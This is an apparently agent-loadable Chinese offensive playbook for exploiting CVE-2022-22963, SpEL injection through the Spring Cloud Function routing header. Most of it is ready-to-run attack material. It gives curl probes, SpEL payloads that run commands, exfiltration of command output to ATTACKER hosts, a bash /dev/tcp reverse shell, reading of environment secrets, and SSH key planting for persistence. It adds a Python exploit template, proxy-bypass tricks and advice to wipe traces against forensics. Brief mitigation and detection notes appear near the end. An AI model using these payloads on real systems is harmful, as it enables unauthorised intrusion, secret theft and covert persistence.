---
title: Spring Cloud Function 路由表达式注入（CVE-2022-22963）
categories: ["web"]
topics: ["Spring Cloud Function", "CVE-2022-22963", "SpEL 注入", "functionRouter", "无回显利用"]
signals: ["functionRouter", "spring.cloud.function.routing-expression", "spring-cloud-function", "SpEL", "22963"]
load_when: 目标是 Spring Cloud Function 应用并暴露 /functionRouter（或 /function/{name}），需要验证或利用路由头 SpEL 注入时加载。
---

# Spring Cloud Function 路由表达式注入（CVE-2022-22963）

> **适用版本**：Spring Cloud Function 3.1.6、3.2.0–3.2.2 受影响，官方修复版本 3.1.7 / 3.2.3（修复版本号需核实；3.0.x 与 3.1.0–3.1.5 是否同样暴露也需核实，建议一律按受影响处理）。
> **最后更新**：2026-12-06
> **覆盖**：`/functionRouter` 的暴露条件与指纹、`spring.cloud.function.routing-expression` 请求头 SpEL 注入、命令执行的回显/出网/时间盲三条验证路径、与 Spring Cloud Gateway CVE-2022-22947 的区别、检测与加固。
> **参考**：见文末「参考来源」。

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**第一信号**：`POST /functionRouter` 返回 Spring 默认错误 JSON（`"path":"/functionRouter"`），或 `/function/{name}` 形态的路由存在，且响应头/`/actuator/info` 里能看到 `spring-cloud-function`。

**5 分钟 bash 清单**

```bash
T=http://TARGET
# 1. 路由端点是否存在（GET 通常 405，必须用 POST）
curl -s -m 5 -o /dev/null -w 'router=%{http_code}\n' -X POST "$T/functionRouter" -H 'Content-Type: text/plain' -d x
# 2. 版本线索
curl -s -m 5 "$T/actuator/info"; curl -s -m 5 "$T/actuator/env" | head -c 600
# 3. 无害 SpEL（算术），观察求值行为与基线差异
curl -s -m 5 -o /dev/null -w 'spel=%{http_code} t=%{time_total}\n' -X POST "$T/functionRouter" \
  -H 'Content-Type: text/plain' -H 'spring.cloud.function.routing-expression: 1+1' -d x
# 4. 时间盲（最可靠）：睡 6 秒并对比基线
curl -s -m 20 -o /dev/null -w 'sleep=%{http_code} t=%{time_total}\n' -X POST "$T/functionRouter" \
  -H 'Content-Type: text/plain' -H 'spring.cloud.function.routing-expression: T(java.lang.Thread).sleep(6000)' -d x
# 5. 出网确认（先在 ATTACKER 起监听）
curl -s -m 8 -o /dev/null -X POST "$T/functionRouter" -H 'Content-Type: text/plain' \
  -H "spring.cloud.function.routing-expression: T(java.lang.Runtime).getRuntime().exec(new String[]{'/bin/bash','-c','curl -s http://ATTACKER/ping'})" -d x
```

| 现象 | 推断 |
| --- | --- |
| `POST /functionRouter` 200/500，错误体含 `"path":"/functionRouter"` | 路由端点存在，可继续测 SpEL |
| 带 `1+1` 头的响应与不带头明显不同（500 vs 404） | 头被求值，极可能可注入 |
| sleep 头使响应延迟 ≈ 6 秒 | **已确认** SpEL 任意执行 |
| 立即 500 且日志有 `SpelEvaluationException` | 表达式被解析但报错（语法/类型问题） |
| 全路径 404、`GET /` 也是 404 | 未启用 web 适配器，或 definition 不含 `functionRouter` |
| 头被丢弃（响应与不带头完全一致） | 目标已修复，或前置代理删除未知头 |
| `/actuator/env` 可读且含 `spring.cloud.function.definition` | 直接确认路由函数是否暴露 |

**判定要点**：CVE-2022-22963 的触发条件不是「用了 Spring Cloud Function」，而是「`functionRouter` 被暴露给 HTTP」。只暴露具名函数（如 `/uppercase`）的应用不受影响（**已验证**自官方描述）。

## 核心知识点

### 根因：请求头被当作 SpEL 求值

`RoutingFunction` 处理消息时读取消息头 `spring.cloud.function.routing-expression`，用 `SpelExpressionParser` + `StandardEvaluationContext` 求值，**结果被当作「要路由到的函数名」**。攻击者控制该头即控制表达式，于是得到任意 SpEL 执行（**已验证**：漏洞公开描述与 PoC 一致）。

关键点：不需要认证、不需要 actuator、一次请求即时执行——这是它比 Gateway 的 CVE-2022-22947 更「省事」的地方。

### functionRouter 的暴露条件

- classpath 里有 `spring-cloud-function-web`（Spring Boot Web 场景的自动配置）。
- `spring.cloud.function.definition` 显式包含 `functionRouter`（大量示例工程与脚手架默认如此），或 `RoutingFunction` 被注册为 bean。
- 端点形态：`POST /functionRouter`；普通函数是 `/function/{name}` 或 `/{name}`（取决于 `spring.cloud.function.web.path`）。
- Cloud Function 的 Web 适配器在 3.x 中走 MVC（`FunctionWebAutoConfiguration`）或 WebFlux，两者都可被同一 payload 打。

### SpEL 能做什么

- 任意静态方法：`T(java.lang.Runtime).getRuntime().exec(...)`、`T(java.lang.ProcessBuilder)`。
- 反射绕过：`T(java.lang.Class).forName(...)`，或 `#root` 上下文里取 `getClass().forName(...)`。
- 文件读写、URL 加载（出网）、系统属性读取（`T(java.lang.System).getProperty('user.dir')`）。
- 返回值会成为函数名；若错误信息回显该名字，就能用它读文件/读环境变量（**需实测**该版本是否回显）。
- JDK 17+ 默认强封装，`Runtime.exec` 仍可用（不涉及私有字段反射）；受限的是 `sun.misc.Unsafe`、`defineClass` 一类（**需实测**）。

### 回显、出网与时间盲

1. **回显**：表达式结果只被当函数名去 `functionCatalog.lookup(...)`，正常路径不会写回 body。若错误信息里带「查不到的函数名」，可构造返回值为命令输出的表达式实现回显（**需实测**，不同小版本错误文案不同）。
2. **出网**：`exec` 起 `curl`/`nc`/`bash -c`，把 `id`、`/etc/passwd`、`env` 带出去——最稳的一条。
3. **时间盲**：`T(java.lang.Thread).sleep(6000)`，对比 `time_total` 基线。CTF 里最常用，因为不需要外网。
4. **落文件**：`exec(new String[]{"bash","-c","touch /tmp/pwned"})`，再通过静态资源、日志或其它端点读取；也可写 crontab、SSH `authorized_keys`。

### 与 Gateway CVE-2022-22947 的区别

| 维度 | Function CVE-2022-22963 | Gateway CVE-2022-22947 |
| --- | --- | --- |
| 入口 | `POST /functionRouter` 的**请求头** | `/actuator/gateway/routes` 的 JSON `filters[].args` |
| 前置条件 | `functionRouter` 暴露即可 | actuator gateway 端点暴露（常需 `management.endpoint.gateway.enabled=true`） |
| 认证 | 通常无 | 端点常无 |
| 触发方式 | 一次请求即时执行 | 先写路由，再 `POST /actuator/gateway/refresh` |
| 载荷形态 | header 值里的 SpEL | args 值里的 SpEL，需二次刷新才求值 |

两者同属「用户输入进 SpEL」，但 PoC 完全不通用，别把 Gateway 的 JSON 打到 `/functionRouter` 上。

### 受影响版本与修复

- 3.1.6、3.2.0、3.2.1、3.2.2 受影响；3.1.7、3.2.3 修复（官方公告；3.0.x / 3.1.0–3.1.5 的边界**需核实**）。
- 修复思路：路由表达式不再从 header 读取，只允许来自配置，并收紧求值上下文。
- 临时缓解：WAF 拦截 `spring.cloud.function.routing-expression` 头；`spring.cloud.function.definition` 去掉 `functionRouter`；入口网关剥离该头；把 actuator 与业务端口分离。

## 攻击链与解题流程

### Step 1 端点与版本指纹

**目的**：确认 `/functionRouter` 存在、确认应用是 Cloud Function 而不是普通 Spring MVC。

**命令**

```bash
T=http://TARGET
curl -s -m 5 -o /dev/null -w 'get=%{http_code}\n' "$T/functionRouter"
curl -s -m 5 -o /dev/null -w 'post=%{http_code}\n' -X POST "$T/functionRouter" -H 'Content-Type: text/plain' -d x
curl -s -m 5 "$T/actuator/info" -o info.json -w '%{http_code}\n'
curl -s -m 5 "$T/actuator/env" | grep -o 'spring.cloud.function[^,]*' | head
```

**前提**：目标 HTTP 可达。

**失败分支**：`GET` 返回 405 而 `POST` 500 → 正常，端点存在；两者都 404 → 可能改过 `spring.cloud.function.web.path`（试 `/fn/functionRouter`）；`/actuator/*` 全 401 → 只做盲打，不影响后续。

### Step 2 无害求值确认

**目的**：用无副作用的表达式确认「头被求值」，避免上来就执行命令触发告警。

**命令**

```bash
T=http://TARGET
for e in '1+1' "'hello'" 'T(java.lang.System).getProperty("java.version")'; do
  printf '%-55s' "$e"
  curl -s -m 8 -o /dev/null -w '%{http_code} %{time_total}\n' -X POST "$T/functionRouter" \
    -H 'Content-Type: text/plain' -H "spring.cloud.function.routing-expression: $e" -d x
done
```

**前提**：Step 1 端点存在。

**失败分支**：三个表达式与基线响应完全一致 → 头未参与求值（已修复或代理删头）；出现 500 但错误文案一致 → 表达式语法未被接受，换 `#root` 形态或加引号。

### Step 3 时间盲确认执行

**目的**：不依赖外网、不落文件地证明 RCE。

**命令**

```bash
T=http://TARGET
curl -s -m 5 -o /dev/null -w 'base  %{time_total}\n' -X POST "$T/functionRouter" -H 'Content-Type: text/plain' -d x
curl -s -m 20 -o /dev/null -w 'sleep %{time_total}\n' -X POST "$T/functionRouter" \
  -H 'Content-Type: text/plain' -H 'spring.cloud.function.routing-expression: T(java.lang.Thread).sleep(6000)' -d x
```

**前提**：Step 2 表明头被求值。

**失败分支**：延迟只有 0.1s → 表达式未执行；两次都超时 → 目标侧有统一超时，改用 3 秒并做三次采样取中位数；延迟不稳定 → 换 `T(java.lang.Runtime).getRuntime().exec("sleep 5")`（注意 `exec(String)` 不走 shell，但 `sleep` 是独立二进制，可行）。

### Step 4 命令执行与结果外带

**目的**：拿到真实命令输出。

**命令**

```bash
# 先在攻击机监听：python3 -m http.server 8000 或 nc -lvnp 4444
T=http://TARGET; A=http://ATTACKER:8000
curl -s -m 10 -o /dev/null -X POST "$T/functionRouter" -H 'Content-Type: text/plain' \
 -H "spring.cloud.function.routing-expression: T(java.lang.Runtime).getRuntime().exec(new String[]{'/bin/bash','-c','id | base64 -w0 | xargs -I{} curl -s $A/{}'})" -d x
# 反连 shell（出网放行时）
curl -s -m 10 -o /dev/null -X POST "$T/functionRouter" -H 'Content-Type: text/plain' \
 -H "spring.cloud.function.routing-expression: T(java.lang.Runtime).getRuntime().exec(new String[]{'/bin/bash','-c','bash -i >& /dev/tcp/ATTACKER/4444 0>&1'})" -d x
```

**前提**：目标可出网，或与攻击机同网段。

**失败分支**：监听无请求 → 目标禁出网，退回时间盲 + 落文件；base64 里出现 `/` `+` 污染 URL → 改用 `tr '+/' '-_'` 或写文件后再读；`/bin/bash` 不存在（alpine）→ 换 `/bin/sh`。

### Step 5 落地与横向

**目的**：把一次性 RCE 变成稳定访问，或读出配置里的下一跳凭据。

**命令**

```bash
# 读环境与配置（结果走外带）
EXPR="T(java.lang.Runtime).getRuntime().exec(new String[]{'/bin/bash','-c','env;cat /proc/1/environ|tr \"\\0\" \"\\n\"'})"
# 写 SSH key（有对应用户时）
EXPR2="T(java.lang.Runtime).getRuntime().exec(new String[]{'/bin/bash','-c','mkdir -p /root/.ssh;echo BASE64KEY>>/root/.ssh/authorized_keys'})"
```

**前提**：Step 4 出网可用。

**失败分支**：写文件后无法登录 → 目标用户非 root、sshd 禁 key 登录；内存马方案（SpEL 反射注册 Filter）在 Boot 3 + JDK17 上常因模块封装失败（**需实测**），优先走文件落地。

## 常见变体与绕过

- **头名大小写**：HTTP 头不区分大小写，Servlet 容器会归一化；有些代理按字符串匹配拦截，`Spring.Cloud.Function.Routing-Expression` 可能绕过（**需实测**容器与代理行为）。
- **代理删头**：不少反代会剥离未知头，此时只能找直连端口或内网入口；也可尝试 `X-Forwarded-*` 透传链。
- **路径变体**：`spring.cloud.function.web.path` 改过时端点是 `/fn/functionRouter`；也试 `/functionRouter/`（尾斜杠）。
- **消息头注入（Stream 场景）**：走 Kafka/AMQP binder 时，消息头同样能携带该表达式，属于另一条链（**仅推测**，需按 binder 实现验证）。
- **无回显时的 DNSLog**：`curl http://$(id|base64 -w0).dns.attacker.tld/`，比 HTTP 回连更容易穿过出网策略。
- **命令拼接陷阱**：`exec(String)` 按空白拆分，不解析管道/重定向；必须 `exec(new String[]{"bash","-c","..."})`。
- **结合 Spring4Shell 思路**：CVE-2022-22965 通过数据绑定改 Tomcat 日志配置写 webshell；有 SpEL 时可直接用 classloader 操纵，但 Boot 3 上限制更多（**需实测**）。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本/说明 | 用途 |
| --- | --- | --- |
| curl | ≥ 7.68 | 全部探测与利用请求 |
| python3 | ≥ 3.8 | 批量探测、时间盲统计、HTTP 回连服务 |
| nc / ncat | 任意 | 反连 shell |
| dnslog 平台 | 任意公网可用 | 无回显外带 |
| Spring Cloud Function | 3.1.6 / 3.2.0–3.2.2（受影响） | 目标组件 |
| JDK | 8–21 均可（`exec` 不依赖反射） | 运行环境 |

### 模板 A：时间盲检测（低噪声）

```bash
#!/usr/bin/env bash
# cve22963_probe.sh <base_url>
set -u
T=${1:?usage: $0 http://host:port}
probe(){ curl -s -m "$2" -o /dev/null -w '%{time_total}' -X POST "$T/functionRouter" \
  -H 'Content-Type: text/plain' ${3:+-H "spring.cloud.function.routing-expression: $3"} -d x; }
base=$(probe 6)
slp=$(probe 20 'T(java.lang.Thread).sleep(5000)')
echo "baseline=$base sleep=$slp"
awk -v b="$base" -v s="$slp" 'BEGIN{ if (s-b > 3.0) print "VULNERABLE (delay)"; else print "no evidence" }'
```

### 模板 B：Python 出网利用骨架

```python
#!/usr/bin/env python3
# cve22963_exec.py <base_url> <callback_url> <command>
import sys,urllib.request
base,cb,cmd=sys.argv[1],sys.argv[2],sys.argv[3]
spel=("T(java.lang.Runtime).getRuntime().exec(new String[]{'/bin/bash','-c',"
      "'{c} | base64 -w0 | xargs -I{{}} curl -s {cb}/{{}}'})").format(c=cmd,cb=cb)
req=urllib.request.Request(base.rstrip('/')+"/functionRouter",data=b"x",method="POST",
    headers={"Content-Type":"text/plain","spring.cloud.function.routing-expression":spel})
try:
    with urllib.request.urlopen(req,timeout=15) as r: print("status",r.status)
except Exception as e: print("err",e)
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 用 GET 探测端点 | 405，误判「不存在」 | 必须 `-X POST`，并带任意 body |
| 不带 body / Content-Type | 400，看似不可利用 | 加 `-H 'Content-Type: text/plain' -d x` |
| 期待响应里出现命令输出 | 只看到 500 通用错误 | 改为 OOB 外带或时间盲；先确认错误文案是否回显函数名 |
| `exec("id > /tmp/x")` | 无效果 | `exec(String)` 不解析 shell，改数组 + `bash -c` |
| sleep 只设 1 秒 | 抖动误判 | 用 5–8 秒，采样 3 次取中位数，与基线对比 |
| 套用 Gateway PoC | 400/500 且无执行 | 那是 `/actuator/gateway/routes` 的 JSON，本漏洞用头 |
| 忽略代理 | 头被剥，判定已修复 | 对比直连端口与经代理的响应差异 |
| header 值含换行 | 请求被拒 | 命令压成单行，用 `;` 串联 |
| 在 Boot 3 上复用老内存马 | `InaccessibleObjectException` | 先验证 `exec` 可用，再考虑文件落地 |
| 忘记清理 | 留下明显进程/文件 | 用完删除落地文件，避免蓝队取证顺藤摸瓜 |

## 进阶方向

- **求值上下文差异**：`StandardEvaluationContext` 与 `SimpleEvaluationContext` 的能力边界，决定 `T()` 与反射是否可用。
- **内存马**：通过 SpEL 反射拿 `ApplicationContext`，动态注册 `Filter`/`Controller`；JDK17 下需绕模块封装，成功率与版本强相关（**需实测**）。
- **Spring Cloud Stream 变体**：消息头注入面、binder 反序列化面与本漏洞的组合。
- **同类 SpEL 面**：`spring.cloud.gateway`、Spring Integration 的 channel 表达式、Thymeleaf/Spring Security 的表达式注入，payload 结构可迁移。
- **检测规则**：HTTP 日志中出现 `spring.cloud.function.routing-expression`、`SpelEvaluationException` 堆栈、`/functionRouter` 异常 500 突增、`Runtime.exec` 相关进程树异常。

## 参考来源

1. Spring 官方安全公告 CVE-2022-22963 — https://spring.io/security/cve-2022-22963 （访问于 2026-12-06）
2. NVD CVE-2022-22963 — https://nvd.nist.gov/vuln/detail/CVE-2022-22963 （访问于 2026-12-06）
3. Spring Cloud Function 参考文档 — https://docs.spring.io/spring-cloud-function/reference/ （访问于 2026-12-06）
4. spring-cloud-function 源码仓库 — https://github.com/spring-cloud/spring-cloud-function （访问于 2026-12-06）
5. Spring 官方安全公告 CVE-2022-22947（Gateway）— https://spring.io/security/cve-2022-22947 （访问于 2026-12-06）
6. Spring Framework SpEL 文档 — https://docs.spring.io/spring-framework/reference/core/expressions.html （访问于 2026-12-06）
7. GitHub Advisory Database（Spring Cloud Function 相关条目）— https://github.com/advisories （访问于 2026-12-06）
8. NVD CVE-2022-22965（Spring4Shell，对照用）— https://nvd.nist.gov/vuln/detail/CVE-2022-22965 （访问于 2026-12-06）
